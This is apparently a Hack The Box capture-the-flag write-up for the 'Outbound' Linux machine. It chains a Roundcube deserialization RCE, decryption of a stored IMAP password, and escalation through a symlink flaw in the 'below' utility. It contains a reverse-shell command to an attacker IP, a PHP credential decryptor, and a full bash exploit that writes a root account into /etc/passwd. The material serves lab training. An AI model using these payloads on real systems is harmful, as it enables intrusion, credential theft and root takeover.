# Outbound — Hack The Box Writeup
![](images/1.png)
**Platform:** Hack The Box  
**Machine:** Outbound  
**Operating System:** Linux  
**Initial Access:** Roundcube Authenticated RCE  
**User Access:** IMAP Credential Recovery  
**Privilege Escalation:** CVE-2025-27591 — Below Log Symlink Abuse

---
![](images/2.png)
## 1. Initial Access Information

The Outbound machine provides credentials for an existing webmail account:

| Username | Password |
|---|---|
| `tyler` | `LhKL1o9Nm3X2` |

Our first objective is to identify the exposed services and investigate the web application.

## 2. Reconnaissance

### Port Scanning

I started with a full TCP port scan using RustScan, followed by Nmap service and default-script enumeration.

**Attacker machine:**

```bash
iamwhoiam@stp369:~/HTB/Outbound$ rustscan -a <TARGET_IP> --ulimit 2000 -r 1-65535 -- -A -sC -Pn
```

The scan identified two open ports:

| Port | Service | Version |
|---|---|---|
| 22 | SSH | OpenSSH 9.6p1 Ubuntu |
| 80 | HTTP | nginx 1.24.0 |

The HTTP service redirects visitors to:

```text
http://mail.outbound.htb/
```

I added the hostname to the local hosts file.

```bash
iamwhoiam@stp369:~/HTB/Outbound$ echo "<TARGET_IP> mail.outbound.htb outbound.htb" | sudo tee -a /etc/hosts
```

## 3. Web Application Enumeration

Opening `http://mail.outbound.htb/` reveals a Roundcube Webmail installation.

The supplied credentials allow us to authenticate:

```text
Username: tyler
Password: LhKL1o9Nm3X2
```

After logging in, I identified the Roundcube version as **1.6.10**.

The installation includes plugins that support file-related operations. This increases the application's attack surface and makes the upload functionality worth investigating.

### CVE-2025-49113 — Roundcube Authenticated RCE

CVE-2025-49113 affects vulnerable Roundcube versions, including releases before 1.5.10 and versions from 1.6.0 through 1.6.10.

The vulnerability is caused by insufficient validation of the `_from` parameter in the upload functionality. An authenticated user can exploit PHP object deserialization to achieve remote code execution.

The general exploitation process is:

1. Authenticate using valid Roundcube credentials.
2. Reach the vulnerable upload endpoint.
3. Manipulate the `_from` parameter with a crafted serialized object.
4. Trigger the vulnerable deserialization process.
5. Execute commands on the web server.

A publicly available proof of concept can be used to demonstrate the issue.

### Obtaining a Reverse Shell

First, I started a Netcat listener on the attacker machine.

```bash
iamwhoiam@stp369:~/HTB/Outbound$ nc -lvnp 4444
```

Then I executed the exploit with the supplied Roundcube credentials and a reverse-shell command.

```bash
iamwhoiam@stp369:~/HTB/Outbound$ php CVE-2025-49113.php http://mail.outbound.htb \
tyler LhKL1o9Nm3X2 \
"bash -c 'sh -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1'"
```

The listener received a connection, providing an initial shell as `www-data`.

### Stabilizing the Shell

I upgraded the basic shell to a more usable Bash session:

```bash
www-data@mail:/$ script -c /bin/bash /dev/null
```

We now have command execution in the context of the web server user.

---

## 4. Local Enumeration

After obtaining access, I began inspecting the Roundcube configuration files for database credentials and other useful information.

### Roundcube Configuration

The main configuration file is located at:

```text
/var/www/html/roundcube/config/config.inc.php
```

I inspected it:

```bash
www-data@mail:/$ cat /var/www/html/roundcube/config/config.inc.php
```

The configuration contained the following database connection details:

```php
$config['db_dsnw'] = 'mysql://roundcube:RCDBPass2025@localhost/roundcube';
```

Additional configuration values included:

```php
$config['imap_host'] = 'localhost:143';
$config['smtp_host'] = 'localhost:587';

$config['smtp_user'] = '%u';
$config['smtp_pass'] = '%p';

$config['des_key'] = 'rcmail-!24ByteDESkey*Str';
```

### Discovered Information

| Setting | Value |
|---|---|
| Database user | `roundcube` |
| Database password | `RCDBPass2025` |
| Database name | `roundcube` |
| Database host | `localhost` |
| IMAP service | `localhost:143` |
| SMTP service | `localhost:587` |
| Encryption key | `rcmail-!24ByteDESkey*Str` |

The `%u` and `%p` placeholders indicate that Roundcube can reuse the authenticated user's username and password for SMTP authentication.

The `des_key` value is particularly important because Roundcube uses it to protect stored credentials.

### Checking Mail Services

I also verified whether the IMAP and SMTP services were running.

```bash
www-data@mail:/$ ps aux | grep dovecot
```

The output showed the Dovecot processes.

Next, I checked Postfix:

```bash
www-data@mail:/$ ps aux | grep postfix
```

The Postfix master and queue-management processes were also present.

This confirmed that the machine had an active mail stack that we could investigate further.

---

## 5. Accessing the Roundcube Database

Since the database credentials were available in the configuration file, I connected to the local MySQL/MariaDB service.

```bash
www-data@mail:/$ mysql -u roundcube -pRCDBPass2025 -h localhost roundcube
```

I queried the `users` table:

```sql
MariaDB [roundcube]> SELECT * FROM users;
```

The database contained three accounts:

| User ID | Username | Mail Host |
|---|---|---|
| 1 | jacob | localhost |
| 2 | mel | localhost |
| 3 | tyler | localhost |

The `preferences` column contained serialized application settings. It did not directly provide another user's password.

### Inspecting Stored Sessions

Roundcube also maintains session information in its database.

I queried the session table:

```sql
MariaDB [roundcube]> SELECT * FROM session;
```

One of the returned records belonged to `jacob`.

The important fields included:

- `username`: jacob
- `password`: encrypted IMAP password
- `storage_host`: localhost
- `storage_port`: 143

The session's `vars` field contained Base64-encoded serialized PHP data.

This gave us an encrypted password that could potentially be recovered using the encryption key discovered earlier.

---

## 6. Recovering Jacob's IMAP Password

### Decoding the Session Data

I copied the Base64 value from the `vars` column and decoded it on the attacker machine.

```bash
iamwhoiam@stp369:~/HTB/Outbound$ echo '<BASE64_SESSION_DATA>' | base64 -d > decoded_session.txt
```

The decoded data contained the following entries:

```text
username|s:5:"jacob"
password|s:32:"L7Rv00A8TuwJAr67kITxxcSgnIk25Am/"
```

The password value was still encrypted.

However, we already had the Roundcube encryption key:

```text
rcmail-!24ByteDESkey*Str
```

### Method 1 — Decrypting with OpenSSL

Roundcube's decryption implementation uses the configured encryption method. In this installation, the relevant method is `DES-EDE3-CBC`.

I created a small PHP script to reproduce the decryption process:

```php
<?php

$data = base64_decode('L7Rv00A8TuwJAr67kITxxcSgnIk25Am/');
$key = 'rcmail-!24ByteDESkey*Str';

$iv = substr($data, 0, 8);
$cipher = substr($data, 8);

$clear = openssl_decrypt(
    $cipher,
    'DES-EDE3-CBC',
    $key,
    OPENSSL_RAW_DATA,
    $iv
);

echo "Decrypted: $clear\n";

?>
```

Save it as `decrypt.php` and execute it:

```bash
iamwhoiam@stp369:~/HTB/Outbound$ php decrypt.php
```

The recovered password was:

```text
595mO8DmwGeD
```

### Method 2 — Using Roundcube's Built-in Decryptor

Roundcube also includes a utility named `decrypt.sh`, which internally calls its own decryption function.

On the compromised machine, the utility was available at:

```text
/var/www/html/roundcube/public_html/roundcube/bin/decrypt.sh
```

I used it to decrypt the stored password directly:

```bash
www-data@mail:/$ /var/www/html/roundcube/public_html/roundcube/bin/decrypt.sh 'L7Rv00A8TuwJAr67kITxxcSgnIk25Am/'
```

It returned the same result:

```text
595mO8DmwGeD
```

We now had valid IMAP credentials for Jacob.

| Username | Password |
|---|---|
| jacob | `595mO8DmwGeD` |

---

## 7. Reading Jacob's Emails

The session information indicated that Jacob's inbox contained two messages.

With the recovered credentials, I connected to the local IMAP service and accessed his mailbox.

The emails included a password-reset message containing another credential:

```text
gY4Wr3a1evp4
```

This password could be reused for SSH authentication.

### SSH Login

From the attacker machine:

```bash
iamwhoiam@stp369:~/HTB/Outbound$ ssh jacob@<TARGET_IP>
```

When prompted, I supplied the recovered password:

```text
gY4Wr3a1evp4
```

The login succeeded, giving us an interactive shell as `jacob`.

I then retrieved the user flag:

```bash
jacob@outbound:~$ cat user.txt
```

<text>At this point, the user-level objective was complete. The next step was to investigate Jacob's elevated permissions.</text>

---

## 8. Privilege Escalation

### Checking Sudo Permissions

I checked which commands Jacob could execute with elevated privileges:

```bash
jacob@outbound:~$ sudo -l
```

The output showed:

```text
Matching Defaults entries for jacob on outbound:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User jacob may run the following commands on outbound:
    (ALL : ALL) NOPASSWD: /usr/bin/below *, !/usr/bin/below --config*, !/usr/bin/below --debug*, !/usr/bin/below -d*
```

Jacob could run `/usr/bin/below` as root without a password, subject to the listed argument restrictions.

### Understanding Below

`below` is a Linux performance-monitoring utility written in Rust. It supports live monitoring, recording, replaying, and inspecting historical system data.

I checked its available options:

```bash
jacob@outbound:~$ below -h
```

The help output listed these subcommands:

```text
Commands:
  live
  record
  replay
  debug
  dump
  snapshot
  help
```

The sudoers configuration specifically blocked arguments involving:

- `--config`
- `--debug`
- `-d`

Instead of attempting to bypass those restrictions directly, I investigated the application's logging behavior.

### CVE-2025-27591

Research into the `below` utility revealed **CVE-2025-27591**.

The vulnerability affects versions before 0.9.0. The application creates its logging directory under:

```text
/var/log/below/
```

The directory permissions can allow an unprivileged local user to manipulate files within it.

The important security issue is that the privileged application follows symbolic links when opening its log files.

This can create a path for an unprivileged user to influence writes performed by a root process.

### Understanding the Logging Mechanism

The application's logging implementation uses Rust's `OpenOptions` API:

```rust
pub fn setup(init: InitToken, path: PathBuf, debug: bool) -> slog::Logger {
    let file = match OpenOptions::new()
        .create(true)
        .append(true)
        .open(path)
    {
        ...
    };

    setup_log(init, file, debug)
}
```

The relevant behavior is:

- The log file is opened with create and append permissions.
- The application follows a symbolic link if the supplied path points to one.
- The logging system writes messages through the opened file handle.

The `below` application uses a log file under `/var/log/below/`.

### Identifying a Controllable Error Message

I examined the `replay` command because it accepts a user-controlled `--time` argument.

The application attempts to parse the supplied value as a timestamp. When parsing fails, it returns an error containing the invalid input.

The top-level execution function catches the error and writes it to the log.

The important sequence is:

1. `below` initializes its logger.
2. The selected subcommand executes.
3. An invalid date causes the command to return an error.
4. The error handler writes the error message to the log file.

This provides an attacker-controlled string that can reach a log file opened by the privileged process.

### Testing the Logging Behavior

I tested the behavior using an invalid time value:

```bash
jacob@outbound:~$ sudo below replay --time 'hello from axura'
```

The supplied text appeared in the resulting log output.

This confirmed that the `--time` argument could influence a message written by the root-executed application.

---

## 9. Exploiting the Log File Write

The next step was to redirect the log file to a sensitive system file.

The exploit uses a symbolic link between the `below` log path and `/etc/passwd`.

The vulnerable log-writing behavior can then be combined with newline characters in the invalid date input to introduce a new account entry.

### Preparing the Payload

The goal is to create an account named `axura` with UID 0 and GID 0.

First, a SHA-512 password hash can be generated:

```bash
jacob@outbound:~$ openssl passwd -6 'Axura@4sure'
```

The resulting hash is used in a new `/etc/passwd` entry:

```text
axura:<SHA512_HASH>:0:0:root:/root:/bin/bash
```

The fields represent:

| Field | Meaning |
|---|---|
| axura | Username |
| SHA512_HASH | Password hash |
| 0 | UID |
| 0 | GID |
| root | User description |
| /root | Home directory |
| /bin/bash | Login shell |

### Exploit Script

The following script automates the process:

```bash
#!/usr/bin/env bash

# CVE-2025-27591 - Below log file symlink abuse
# Objective: Create a UID 0 account through the vulnerable logging path.

TARGET="/etc/passwd"
LINK="/var/log/below/error_root.log"
USER="axura"
PASS="Axura@4sure"

echo "[*] Preparing privilege escalation..."

# Verify that the vulnerable utility is permitted through sudo.
sudo -l | grep -q '/usr/bin/below' || {
    echo "[!] Required sudo permission was not found."
    exit 1
}

# Generate a SHA-512 password hash.
HASH=$(openssl passwd -6 "$PASS")

# Build the account entry.
PAYLOAD_LINE="${USER}:${HASH}:0:0:root:/root:/bin/bash"

# Redirect the log path to /etc/passwd.
ln -sf "$TARGET" "$LINK"

echo "[*] Log path redirected."

# Insert newline characters so the account entry is written
# as a separate line when the error message is logged.
PAYLOAD=$'\n'"$PAYLOAD_LINE"$'\nBADDATE'

echo "[*] Triggering the logging operation..."

sudo /usr/bin/below replay --time "$PAYLOAD" 2>/dev/null

echo "[+] Exploit attempt completed."
echo "[*] Try: su $USER"
```

Save the script as `exploit.sh`, then execute it:

```bash
jacob@outbound:~$ chmod +x exploit.sh
jacob@outbound:~$ ./exploit.sh
```

The exploit attempts to make the privileged `below` process write the crafted account entry through the redirected log path.

**Important:** The result depends on the target's exact file permissions, log path, and application behavior. Confirm that the account entry was created before attempting to use it.

### Obtaining Root Access

If the account was successfully added, switch to it:

```bash
jacob@outbound:~$ su axura
```

Enter the password:

```text
Axura@4sure
```

Since the new account has UID 0, it has root-equivalent privileges.

Verify the result:

```bash
axura@outbound:~# id
```

Expected identity:

```text
uid=0(axura) gid=0(root) groups=0(root)
```

Finally, retrieve the root flag:

```bash
axura@outbound:~# cat /root/root.txt
```
![](images/3.png)
---

## 10. Attack Chain Summary

| Stage | Technique | Result |
|---|---|---|
| Reconnaissance | RustScan and Nmap | Identified SSH and HTTP |
| Web enumeration | Roundcube 1.6.10 | Found the webmail application |
| Initial access | CVE-2025-49113 | Remote command execution as `www-data` |
| Credential discovery | Roundcube configuration | Recovered database credentials and encryption key |
| Database enumeration | MySQL session inspection | Obtained Jacob's encrypted IMAP password |
| Password recovery | Roundcube 3DES decryption | Recovered Jacob's IMAP password |
| Mailbox access | IMAP | Discovered an SSH password |
| User access | SSH | Logged in as `jacob` |
| Privilege escalation | CVE-2025-27591 | Abused `below` logging behavior |
| Root access | UID 0 account | Obtained root-equivalent access |

## 11. Security Lessons

This machine demonstrates how several seemingly separate weaknesses can combine into a complete system compromise.

- **Keep web applications updated:** Vulnerable Roundcube versions can expose authenticated users to remote code execution.
- **Protect configuration files:** Database passwords and encryption keys should not be accessible to compromised web processes.
- **Secure session storage:** Encrypted credentials remain at risk when the encryption key is stored alongside application configuration.
- **Avoid password reuse:** Credentials recovered from one service should not provide access to another service.
- **Restrict privileged utilities:** Sudo rules should be carefully evaluated, including the behavior of allowed subcommands and their arguments.
- **Protect log directories:** Privileged applications should avoid following attacker-controlled symbolic links when opening log files.
- **Validate log input:** User-controlled error messages should not allow newline-based log injection into sensitive files.

## Conclusion

Outbound demonstrates a multi-stage attack chain beginning with an authenticated Roundcube vulnerability. Access to the web server exposed database credentials and the encryption key, which allowed recovery of a stored IMAP password. An email then revealed credentials that could be reused for SSH access as Jacob.

The final escalation path involved the `below` monitoring utility and its vulnerable logging behavior. By manipulating the log destination and controlling the error message, it was possible to target a root-owned system file and obtain UID 0 access.

The main takeaway is that application vulnerabilities, exposed secrets, password reuse, and unsafe privileged logging can combine to create a serious security compromise.
